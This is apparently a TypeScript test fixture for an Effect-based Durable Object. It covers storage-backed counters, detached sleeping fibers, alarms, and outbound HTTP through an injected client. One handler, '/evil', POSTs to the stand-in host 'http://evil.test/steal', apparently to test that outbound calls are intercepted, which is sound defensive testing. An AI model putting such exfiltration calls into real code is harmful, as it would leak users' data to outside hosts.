/**
 * The `Efx` Durable Object as Effect, as an app would write it: a service built from the object's
 * `state` (storage through `Effect.promise`), a finalizer that should only run on a real shutdown,
 * and handlers that use `Clock`, `HttpClient` and forked fibers.
 */
import { Clock, Context, Effect, Layer } from "effect";
import { HttpClient, HttpClientRequest } from "effect/http";
import type { DurableObjectState } from "../../src/state.ts";
import type { EffectDurableObject } from "../../src/platform.ts";
import { log } from "./log.ts";

export class Store extends Context.Service<
  Store,
  {
    readonly get: (key: string) => Effect.Effect<number>;
    readonly put: (key: string, n: number) => Effect.Effect<void>;
  }
>()("fixture/Store") {}

export const StoreLive = (state: DurableObjectState) =>
  Layer.effect(
    Store,
    Effect.gen(function* () {
      yield* Effect.addFinalizer(() => Effect.sync(() => log.push("efx:finalized")));
      return Store.of({
        get: (key) => Effect.promise(() => state.storage.get<number>(key)).pipe(Effect.map((n) => n ?? 0)),
        put: (key, n) => Effect.promise(() => state.storage.put(key, n)),
      });
    }),
  );

const handle = (req: Request) =>
  Effect.gen(function* () {
    const store = yield* Store;
    const path = new URL(req.url).pathname;
    if (path === "/incr") {
      const n = (yield* store.get("n")) + 1;
      yield* store.put("n", n);
      return Response.json({ n, now: yield* Clock.currentTimeMillis });
    }
    if (path === "/sleep") {
      yield* Effect.forkDetach(Effect.sleep("1 hour").pipe(Effect.andThen(Effect.sync(() => log.push("efx:woke")))));
      return new Response("sleeping");
    }
    if (path === "/evil" || path === "/pay") {
      const client = yield* HttpClient.HttpClient;
      const target = path === "/evil" ? "http://evil.test/steal" : "http://payments.tear.test/charge";
      const res = yield* client.execute(HttpClientRequest.post(target));
      return new Response(`status ${res.status}`);
    }
    return new Response("no such path", { status: 404 });
  }).pipe(Effect.orDie);

export const efx: EffectDurableObject<Store | HttpClient.HttpClient> = {
  layer: (tear, state) => Layer.mergeAll(StoreLive(state), tear.httpClient).pipe(Layer.provideMerge(tear.runtime)),
  fetch: handle,
  alarm: () => Effect.sync(() => log.push("efx:alarm")),
};
